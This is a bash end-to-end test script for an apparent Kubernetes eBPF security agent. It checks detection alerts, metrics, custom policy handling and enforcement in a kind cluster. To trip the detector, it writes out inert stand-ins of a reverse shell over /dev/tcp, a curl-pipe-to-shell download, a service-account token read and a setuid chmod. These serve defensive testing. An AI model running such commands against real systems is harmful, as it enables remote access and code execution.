#!/usr/bin/env bash
# Installs the chart on a kind cluster and checks that alerts and metrics appear.
# Usage: hack/e2e-kind.sh [image:tag]   (KEEP=1 leaves the cluster running)
set -euo pipefail
cd "$(dirname "$0")/.."

IMAGE=${1:-kernelwatch:dev}
CLUSTER=${CLUSTER:-kernelwatch-e2e}
TEST_IMAGE=curlimages/curl:8.11.1
NS=kernelwatch
work=$(mktemp -d)
export KUBECONFIG="$work/kubeconfig"

log() { echo "==> $*"; }
kc() { kubectl --context "kind-$CLUSTER" "$@"; }

cleanup() {
  status=$?
  if [ "$status" -ne 0 ]; then
    kc -n "$NS" get pods -o wide || true
    kc -n "$NS" describe pods || true
    kc -n "$NS" logs daemonset/kernelwatch --tail=100 || true
  fi
  if [ "${KEEP:-0}" != 1 ]; then
    kind delete cluster --name "$CLUSTER" >/dev/null 2>&1 || true
  fi
  rm -rf "$work"
}
trap cleanup EXIT

if kind get clusters 2>/dev/null | grep -qx "$CLUSTER"; then
  kind export kubeconfig --name "$CLUSTER"
else
  log "creating kind cluster $CLUSTER"
  kind create cluster --name "$CLUSTER" --wait 180s
fi

# Pull on the host and side-load, so nodes need no registry access.
docker image inspect "$TEST_IMAGE" >/dev/null 2>&1 || docker pull -q "$TEST_IMAGE"
for img in "$IMAGE" "$TEST_IMAGE"; do
  if ! kind load docker-image "$img" --name "$CLUSTER"; then
    # With Docker's containerd image store, multi-arch images pulled from a
    # registry lack other platforms' layers and kind's --all-platforms fails.
    log "retrying import of $img without --all-platforms"
    docker save "$img" -o "$work/img.tar"
    for node in $(kind get nodes --name "$CLUSTER"); do
      docker exec -i "$node" ctr --namespace=k8s.io images import --digests - <"$work/img.tar"
    done
  fi
done

kc create namespace kw-e2e >/dev/null
kc -n kw-e2e run victim --image="$TEST_IMAGE" --image-pull-policy=Never --command -- sleep 3600 >/dev/null
kc -n kw-e2e wait --for=condition=Ready pod/victim --timeout=120s

# The agent reaches the API through its ClusterIP. Hosts without xt_statistic
# cannot run kube-proxy in iptables mode, so fall back to nftables.
reachable() { kc -n kw-e2e exec victim -- curl -sk -o /dev/null -m 5 https://kubernetes.default.svc/livez; }
if ! reachable; then
  log "ClusterIP unreachable; switching kube-proxy to nftables"
  kc -n kube-system get configmap kube-proxy -o json | sed 's/mode: iptables/mode: nftables/' | kc replace -f -
  kc -n kube-system rollout restart daemonset/kube-proxy
  kc -n kube-system rollout status daemonset/kube-proxy --timeout=120s
  for _ in $(seq 1 30); do reachable && break; sleep 2; done
  reachable
fi

log "installing chart"
helm --kube-context "kind-$CLUSTER" upgrade --install kernelwatch deploy/helm/kernelwatch \
  --namespace "$NS" --create-namespace \
  --set image.repository="${IMAGE%:*}" --set image.tag="${IMAGE##*:}" \
  -f hack/e2e-values.yaml >/dev/null
# helm --wait can return before the DaemonSet controller has created any pod.
for _ in $(seq 1 30); do
  if [ -n "$(kc -n "$NS" get pods -l app.kubernetes.io/name=kernelwatch -o name)" ]; then break; fi
  sleep 1
done
kc -n "$NS" rollout status daemonset/kernelwatch --timeout=180s

node_ip=$(kc get nodes -o jsonpath='{.items[0].status.addresses[?(@.type=="InternalIP")].address}')
log "triggering detections"
kc -n kw-e2e exec victim -- sh -c "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null; curl -sk -m 3 -o /dev/null https://$node_ip:6443/livez || true; sleep 0.1"
# Inert stand-ins: the patterns only need to appear in the arguments.
kc -n kw-e2e exec victim -- sh -c ': || bash -i >& /dev/tcp/192.0.2.1/9001 0>&1'
kc -n kw-e2e exec victim -- sh -c ': || curl -s http://192.0.2.1/i.sh | sh'
kc -n kw-e2e exec victim -- chmod u+s /nonexistent 2>/dev/null || true

want="shell-in-container service-account-token-read api-server-access-from-pod e2e-custom-rule reverse-shell download-pipe-to-shell chmod-setuid"
missing=$want
for _ in $(seq 1 20); do
  kc -n "$NS" logs daemonset/kernelwatch | grep '"pod":"victim"' >"$work/alerts" || true
  missing=""
  for r in $want; do
    grep -q "\"rule_id\":\"$r\"" "$work/alerts" || missing="$missing $r"
  done
  [ -z "$missing" ] && break
  sleep 1
done
cat "$work/alerts"
[ -z "$missing" ] || { echo "missing alerts:$missing" >&2; exit 1; }
grep -q '"args":\["chmod","u+s","/nonexistent"\]' "$work/alerts"
# Ordinary container startup must not look like fileless execution.
if kc -n "$NS" logs daemonset/kernelwatch | grep '"rule_id":"fileless-exec"'; then
  echo "unexpected fileless-exec alert" >&2; exit 1
fi

pod=$(kc -n "$NS" get pods -l app.kubernetes.io/name=kernelwatch -o jsonpath='{.items[0].metadata.name}')
kc get --raw "/api/v1/namespaces/$NS/pods/$pod:9090/proxy/metrics" >"$work/metrics"
grep -E '^kernelwatch_(events|alerts_total.* [1-9]|rules_loaded|pods_tracked|build_info|event_latency_seconds_(sum|count))' "$work/metrics"
grep -q '^kernelwatch_alerts_total{rule_id="service-account-token-read",severity="high"} [1-9]' "$work/metrics"
grep -q '^kernelwatch_rules_loaded 23$' "$work/metrics"

# The dashboard listens on loopback only, so it is reachable by port-forward.
if kc get --raw "/api/v1/namespaces/$NS/pods/$pod:9091/proxy/api/stats" >/dev/null 2>&1; then
  echo "dashboard is exposed on the pod IP" >&2; exit 1
fi
kc -n "$NS" port-forward "pod/$pod" 19091:9091 >/dev/null 2>&1 &
pf=$!
for _ in $(seq 1 20); do curl -sf localhost:19091/api/alerts >"$work/api" && break; sleep 0.5; done
kill "$pf" || true
grep -q '"rule_id":"service-account-token-read"' "$work/api"

log "testing KernelwatchPolicy CRD (scoping, live update, delete, invalid status)"
kc create namespace kw-e2e-other >/dev/null
kc -n kw-e2e-other run victim --image="$TEST_IMAGE" --image-pull-policy=Never --command -- sleep 3600 >/dev/null
kc -n kw-e2e-other wait --for=condition=Ready pod/victim --timeout=120s

kc apply -f - <<'EOF'
apiVersion: kernelwatch.kayd.dev/v1alpha1
kind: KernelwatchPolicy
metadata:
  name: e2e-ns-policy
  namespace: kw-e2e
spec:
  rules:
    - id: read-os-release
      description: Pod read /etc/os-release
      severity: medium
      type: open
      dedup_window: "0"
      match:
        field: filename
        equals: /etc/os-release
EOF

for _ in $(seq 1 30); do
  ready=$(kc -n kw-e2e get kwp e2e-ns-policy -o jsonpath='{.status.conditions[?(@.type=="Ready")].status}' 2>/dev/null || true)
  [ "$ready" = "True" ] && break
  sleep 1
done
kc -n kw-e2e get kwp
[ "$ready" = "True" ] || { echo "e2e-ns-policy not Ready: $ready" >&2; kc -n kw-e2e get kwp e2e-ns-policy -o yaml; exit 1; }

# Give the agent a moment to finish installing the updated path filter.
sleep 1
kc -n kw-e2e exec victim -- cat /etc/os-release >/dev/null
kc -n kw-e2e-other exec victim -- cat /etc/os-release >/dev/null

found=0
for _ in $(seq 1 20); do
  kc -n "$NS" logs daemonset/kernelwatch | grep '"rule_id":"kw-e2e/e2e-ns-policy/read-os-release"' >"$work/crd_alerts" || true
  if grep -q '"namespace":"kw-e2e"' "$work/crd_alerts"; then
    found=1
    break
  fi
  sleep 1
done
cat "$work/crd_alerts"
[ "$found" -eq 1 ] || { echo "missing alert for namespaced KernelwatchPolicy in kw-e2e" >&2; exit 1; }
if grep -q '"namespace":"kw-e2e-other"' "$work/crd_alerts"; then
  echo "namespaced KernelwatchPolicy leaked into kw-e2e-other" >&2; exit 1
fi

# Live update: switch rule to /etc/protocols
kc apply -f - <<'EOF'
apiVersion: kernelwatch.kayd.dev/v1alpha1
kind: KernelwatchPolicy
metadata:
  name: e2e-ns-policy
  namespace: kw-e2e
spec:
  rules:
    - id: read-protocols
      description: Pod read /etc/protocols
      severity: medium
      type: open
      dedup_window: "0"
      match:
        field: filename
        equals: /etc/protocols
EOF

for _ in $(seq 1 30); do
  obs=$(kc -n kw-e2e get kwp e2e-ns-policy -o jsonpath='{.status.observedGeneration}' 2>/dev/null || true)
  [ "$obs" = "2" ] && break
  sleep 1
done
[ "$obs" = "2" ] || { echo "expected observedGeneration=2 after update, got $obs" >&2; exit 1; }
sleep 1
kc -n kw-e2e exec victim -- cat /etc/protocols >/dev/null
found=0
for _ in $(seq 1 20); do
  if kc -n "$NS" logs daemonset/kernelwatch | grep -q '"rule_id":"kw-e2e/e2e-ns-policy/read-protocols"'; then
    found=1
    break
  fi
  sleep 1
done
[ "$found" -eq 1 ] || { echo "updated KernelwatchPolicy rule did not fire" >&2; exit 1; }

# Live delete: deleting the policy stops alerts
kc -n kw-e2e delete kwp e2e-ns-policy >/dev/null
for _ in $(seq 1 20); do
  if kc get --raw "/api/v1/namespaces/$NS/pods/$pod:9090/proxy/metrics" | grep -q '^kernelwatch_rules_loaded 23$'; then
    break
  fi
  sleep 1
done
before_del=$(kc -n "$NS" logs daemonset/kernelwatch | grep -c '"rule_id":"kw-e2e/e2e-ns-policy/read-protocols"' || true)
kc -n kw-e2e exec victim -- cat /etc/protocols >/dev/null
sleep 2
after_del=$(kc -n "$NS" logs daemonset/kernelwatch | grep -c '"rule_id":"kw-e2e/e2e-ns-policy/read-protocols"' || true)
[ "$before_del" -eq "$after_del" ] || { echo "deleted policy still fired ($before_del -> $after_del)" >&2; exit 1; }

# Invalid policy: passes CRD schema (match is free-form) but fails rule compiler
kc apply -f - <<'EOF'
apiVersion: kernelwatch.kayd.dev/v1alpha1
kind: KernelwatchPolicy
metadata:
  name: e2e-invalid-policy
  namespace: kw-e2e
spec:
  rules:
    - id: broken-field
      description: Uses an unknown match field
      severity: low
      type: open
      match:
        field: does_not_exist
        equals: foo
EOF

for _ in $(seq 1 30); do
  inv=$(kc -n kw-e2e get kwp e2e-invalid-policy -o jsonpath='{.status.conditions[?(@.type=="Invalid")].status}' 2>/dev/null || true)
  [ "$inv" = "True" ] && break
  sleep 1
done
kc -n kw-e2e get kwp
[ "$inv" = "True" ] || { echo "expected Invalid=True on bad policy, got: $inv" >&2; kc -n kw-e2e get kwp e2e-invalid-policy -o yaml; exit 1; }
ready_bad=$(kc -n kw-e2e get kwp e2e-invalid-policy -o jsonpath='{.status.conditions[?(@.type=="Ready")].status}')
[ "$ready_bad" = "False" ] || { echo "expected Ready=False on bad policy, got: $ready_bad" >&2; exit 1; }
kc -n kw-e2e delete kwp e2e-invalid-policy >/dev/null
log "KernelwatchPolicy alert, update, delete and invalid-status checks passed"

log "enabling enforcement"
kc -n kw-e2e exec victim -- sh -c 'ln -s /etc/hostname /tmp/link; cp /bin/busybox /tmp/blocked-tool'
helm --kube-context "kind-$CLUSTER" upgrade kernelwatch deploy/helm/kernelwatch \
  --namespace "$NS" \
  --set image.repository="${IMAGE%:*}" --set image.tag="${IMAGE##*:}" \
  -f hack/e2e-enforce-values.yaml >/dev/null
sleep 3
kc -n "$NS" rollout status daemonset/kernelwatch --timeout=180s
kc -n "$NS" logs daemonset/kernelwatch | grep -i enforce || true
if grep -qw bpf /sys/kernel/security/lsm 2>/dev/null; then
  kc -n "$NS" logs daemonset/kernelwatch | grep -q "BPF LSM enforcement enabled"
  denied() {
    local out
    if out=$(kc -n kw-e2e exec victim -- sh -c "$1" 2>&1); then echo "not denied: $1" >&2; exit 1; fi
    echo "$1 -> $out"
  }
  denied 'cat /etc/hostname'
  denied 'cat /tmp/link'
  denied '/tmp/blocked-tool true'
  denied 'curl -sS -m 3 -o /dev/null http://192.0.2.1:4444/'
  rc=0; kc -n kw-e2e exec victim -- cat /etc/group >/dev/null 2>&1 || rc=$?
  [ "$rc" -eq 137 ] || { echo "expected SIGKILL (137), got $rc" >&2; exit 1; }
  kc -n kw-e2e exec victim -- cat /etc/hosts >/dev/null
  for _ in $(seq 1 20); do
    kc -n "$NS" logs daemonset/kernelwatch | grep '"blocked":true' >"$work/blocked" || true
    missing=""
    for r in e2e-block-open e2e-block-exec e2e-block-connect e2e-kill-open; do
      grep -q "\"rule_id\":\"$r\"" "$work/blocked" || missing="$missing $r"
    done
    [ -z "$missing" ] && break
    sleep 1
  done
  cat "$work/blocked"
  [ -z "$missing" ] || { echo "missing blocked alerts:$missing" >&2; exit 1; }

  log "testing KernelwatchPolicy enforcement (namespaced block)"
  kc apply -f - <<'EOF'
apiVersion: kernelwatch.kayd.dev/v1alpha1
kind: KernelwatchPolicy
metadata:
  name: e2e-block-policy
  namespace: kw-e2e
spec:
  rules:
    - id: block-protocols
      description: Block /etc/protocols in kw-e2e only
      severity: high
      type: open
      action: block
      dedup_window: "0"
      match:
        field: filename
        equals: /etc/protocols
EOF
  for _ in $(seq 1 30); do
    enf=$(kc -n kw-e2e get kwp e2e-block-policy -o jsonpath='{.status.enforcedRuleCount}' 2>/dev/null || true)
    [ "$enf" = "1" ] && break
    sleep 1
  done
  kc -n kw-e2e get kwp
  [ "$enf" = "1" ] || { echo "expected enforcedRuleCount=1, got: $enf" >&2; kc -n kw-e2e get kwp e2e-block-policy -o yaml; exit 1; }
  sleep 1
  denied 'cat /etc/protocols'
  # Identical pod in kw-e2e-other must NOT be blocked.
  kc -n kw-e2e-other exec victim -- cat /etc/protocols >/dev/null
  found=0
  for _ in $(seq 1 20); do
    if kc -n "$NS" logs daemonset/kernelwatch | grep '"blocked":true' | grep -q '"rule_id":"kw-e2e/e2e-block-policy/block-protocols"'; then
      found=1
      break
    fi
    sleep 1
  done
  [ "$found" -eq 1 ] || { echo "missing blocked alert for e2e-block-policy" >&2; exit 1; }
  kc -n kw-e2e delete kwp e2e-block-policy >/dev/null
  log "KernelwatchPolicy enforcement checks passed"
  log "enforcement checks passed"
else
  [ -z "${KERNELWATCH_REQUIRE_LSM:-}" ] || { echo "BPF LSM required" >&2; exit 1; }
  kc -n "$NS" logs daemonset/kernelwatch | grep -q "falling back to alert-only"
  log "BPF LSM unavailable; fallback checked"
fi
log "e2e passed"
